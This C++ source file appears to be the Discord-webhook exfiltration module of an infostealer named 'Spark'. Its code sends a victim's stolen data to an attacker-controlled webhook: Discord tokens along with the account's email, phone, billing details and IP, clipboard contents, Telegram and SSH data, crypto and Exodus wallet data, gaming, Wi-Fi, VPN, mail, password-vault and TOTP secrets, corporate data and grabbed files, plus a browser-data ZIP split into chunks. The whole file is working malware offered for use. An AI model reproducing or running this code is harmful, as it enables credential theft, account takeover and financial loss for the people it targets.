#include "discord.h"
#include "report.h"
#include "../net/http.h"
#include "../net/multipart.h"
#include "../config.h"
#include "../utils/str.h"
#include <windows.h>
#include <iostream>

namespace {
const char* kBoundary = "----SparkBoundaryDC1234";
const int kColor = 5814783;

bool DcSendEmbed(const std::string& title, const std::string& desc) {
    std::wstring url = Utf8ToWide(DC_WEBHOOK);
    std::string body = "{\"username\":\"Spark\",\"embeds\":[{\"title\":\""
                     + JsonEscape(TruncUtf8(title, 250, "")) + "\",\"description\":\""
                     + JsonEscape(TruncUtf8(desc, 4000)) + "\",\"color\":"
                     + std::to_string(kColor) + "}]}";
    std::string resp;
    bool ok = HttpPostJson(url, body, resp);
    Sleep(700);  // pacing anti-flood del webhook
    return ok;
}

bool DcSendClipEmbed(const std::string& caption) {
    return DcSendEmbed("Clipboard", caption);
}

static bool DcSendZip(const Package& pkg, const std::string& embedJson) {
    // ZIP en partes de 24MB (limite de adjunto), con reintento y diagnostico
    std::cout << "[dc] zip " << pkg.zipName << " " << (pkg.data.size() / 1024) << " KB\n";
    std::wstring url = Utf8ToWide(DC_WEBHOOK);
    const size_t kChunk = 24 * 1024 * 1024;
    size_t total = pkg.data.size();
    size_t parts = (total + kChunk - 1) / kChunk;
    if (!parts) parts = 1;
    for (size_t i = 0; i < parts; i++) {
        size_t off = i * kChunk;
        size_t len = (total - off > kChunk) ? kChunk : (total - off);
        std::string fname = pkg.zipName;
        if (parts > 1) {
            size_t dot = fname.rfind('.');
            std::string stem = (dot == std::string::npos) ? fname : fname.substr(0, dot);
            fname = stem + ".part" + std::to_string(i + 1) + "of" + std::to_string(parts) + ".zip";
        }
        std::vector<uint8_t> body;
        if (i == 0 && !embedJson.empty())
            MpAddJson(body, kBoundary, "{\"username\":\"Spark\",\"embeds\":[" + embedJson + "]}");
        else
            MpAddJson(body, kBoundary, "{\"username\":\"Spark\"}");
        MpAddFile(body, kBoundary, "files[0]", fname, "application/zip",
                  total ? pkg.data.data() + off : nullptr, len);
        MpEnd(body, kBoundary);
        bool sent = false;
        for (int att = 0; att < 2 && !sent; att++) {
            if (att) Sleep(6000);
            std::string resp;
            int status = 0;
            sent = HttpPostMultipartEx(url, body, kBoundary, resp, &status, 180000);
            if (!sent) {
                std::string snip = resp.size() > 300 ? resp.substr(0, 300) : resp;
                std::cout << "[dc] zip part " << (i + 1) << "/" << parts
                          << " error status=" << status << " resp=" << snip << "\n";
            }
            Sleep(1000);
        }
        if (!sent) return false;
    }
    return true;
}
}

static std::string EmbedField(const std::string& name, const std::string& val, bool inl) {
    std::string v = TruncUtf8(val, 1000);
    if (v.empty()) v = "None";
    return "{\"name\":\"" + JsonEscape(name) + "\",\"value\":\"" + JsonEscape(v)
         + "\",\"inline\":" + (inl ? "true" : "false") + "}";
}

static std::string TokenEmbed(const DiscordHit& h, const std::string& pip,
                              const std::string& foot) {
    std::string title = h.username;
    if (!h.id.empty()) title += " (" + h.id + ")";
    std::string av = DiscordAvatarUrl(h);
    std::string e = "{\"author\":{\"name\":\"Discord Session Detected\","
                    "\"icon_url\":\"" + av + "\"},";
    e += "\"title\":\"" + JsonEscape(TruncUtf8(title, 250, "")) + "\",";
    e += "\"description\":\"" + JsonEscape("Token:\n```" + h.token + "```") + "\",";
    e += "\"color\":9109504,";
    e += "\"thumbnail\":{\"url\":\"" + av + "\"},";
    e += "\"fields\":[";
    e += EmbedField("Email:", "```" + h.email + "```", true) + ",";
    e += EmbedField("IP:", "```" + pip + "```", true) + ",";
    e += EmbedField("Phone:", "```" + h.phone + "```", true) + ",";
    e += EmbedField("Badges:", "```" + h.badges + "```", true) + ",";
    e += EmbedField("Nitro Type:", "```" + h.nitro + "```", true) + ",";
    e += EmbedField("Billing:", "```" + h.billing + "```", true) + ",";
    e += EmbedField("HQ Guilds:", h.guilds.empty() ? "None" : h.guilds, false);
    e += "],\"footer\":{\"text\":\"" + JsonEscape(TruncUtf8(foot, 2000, "")) + "\"}}";
    return e;
}

static bool DcSendTokenEmbeds(const std::vector<DiscordHit>& hits, const std::string& pip,
                              const std::string& foot) {
    std::wstring url = Utf8ToWide(DC_WEBHOOK);
    std::string arr;
    if (hits.empty()) {
        arr = "{\"author\":{\"name\":\"Discord Session Detected\","
              "\"icon_url\":\"https://cdn.discordapp.com/embed/avatars/0.png\"},"
              "\"description\":\"No valid token found.\",\"color\":9109504}";
    } else {
        for (size_t i = 0; i < hits.size() && i < 10; i++) {
            if (i > 0) arr += ",";
            arr += TokenEmbed(hits[i], pip, foot);
        }
    }
    std::string payload = "{\"username\":\"Spark\",\"embeds\":[" + arr + "]}";
    std::string resp;
    bool ok = HttpPostJson(url, payload, resp);
    Sleep(700);
    return ok;
}

void ExfilDC(const std::string& spark, const std::string& clip,
             const std::vector<Shot>& shots, const std::string& host,
             const std::vector<DiscordHit>& hits, const std::string& pip,
             const std::string& foot, const BrowserOut& brow, const TgOut& tg,
             const SshOut& ssh, const Package& pkg,              const CryptoOut& crypto,
             const ExodusOut& exo, const GamingOut& gm,
             const WifiOut& wifi, const VpnOut& vpn,
             const MailOut& mail, const PassmanOut& pm,
             const TotpOut& totp, const CorpOut& corp, const FileGrabOut& fg) {
    (void)shots;
    (void)host;
    if (DcSendEmbed("Spark Report", spark)) std::cout << "[dc] spark report sent\n";
    else std::cout << "[dc] report error\n";

    if (DcSendClipEmbed(BuildClip(clip))) std::cout << "[dc] clipboard summary sent\n";
    else std::cout << "[dc] clipboard error\n";

    if (DcSendTokenEmbeds(hits, pip, foot)) std::cout << "[dc] tokens sent\n";
    else std::cout << "[dc] token error\n";

    if (DcSendEmbed("Telegram", tg.summary)) std::cout << "[dc] telegram sent\n";
    else std::cout << "[dc] telegram error\n";

    if (DcSendEmbed("SSH", ssh.summary)) std::cout << "[dc] ssh sent\n";
    else std::cout << "[dc] ssh error\n";

    if (DcSendEmbed("Crypto", BuildCryptoMsg(crypto))) std::cout << "[dc] crypto sent\n";
    else std::cout << "[dc] crypto error\n";

    if (DcSendEmbed("Exodus", BuildExodusMsg(exo))) std::cout << "[dc] exodus sent\n";
    else std::cout << "[dc] exodus error\n";

    if (DcSendEmbed("Gaming", BuildGamingMsg(gm))) std::cout << "[dc] gaming sent\n";
    else std::cout << "[dc] gaming error\n";

    if (DcSendEmbed("Wifi", BuildWifiMsg(wifi))) std::cout << "[dc] wifi sent\n";
    else std::cout << "[dc] wifi error\n";

    if (DcSendEmbed("VPN", BuildVpnMsg(vpn))) std::cout << "[dc] vpn sent\n";
    else std::cout << "[dc] vpn error\n";

    if (DcSendEmbed("Mail", BuildMailMsg(mail))) std::cout << "[dc] mail sent\n";
    else std::cout << "[dc] mail error\n";

    if (DcSendEmbed("Vaults", BuildPassmanMsg(pm))) std::cout << "[dc] vaults sent\n";
    else std::cout << "[dc] vaults error\n";

    if (DcSendEmbed("TOTP", BuildTotpMsg(totp))) std::cout << "[dc] totp sent\n";
    else std::cout << "[dc] totp error\n";

    if (DcSendEmbed("Corp", BuildCorpMsg(corp))) std::cout << "[dc] corp sent\n";
    else std::cout << "[dc] corp error\n";

    if (DcSendEmbed("Files", BuildFileGrabMsg(fg))) std::cout << "[dc] files sent\n";
    else std::cout << "[dc] files error\n";

    // Un solo zip final con todo (embed de resumen + adjunto)
    std::string emb = "{\"title\":\"Browsers\",\"description\":\""
                    + JsonEscape(TruncUtf8(brow.summary, 4000)) + "\",\"color\":"
                    + std::to_string(kColor) + "}";
    if (DcSendZip(pkg, emb)) std::cout << "[dc] zip " << pkg.zipName << " sent\n";
    else std::cout << "[dc] zip error\n";
}
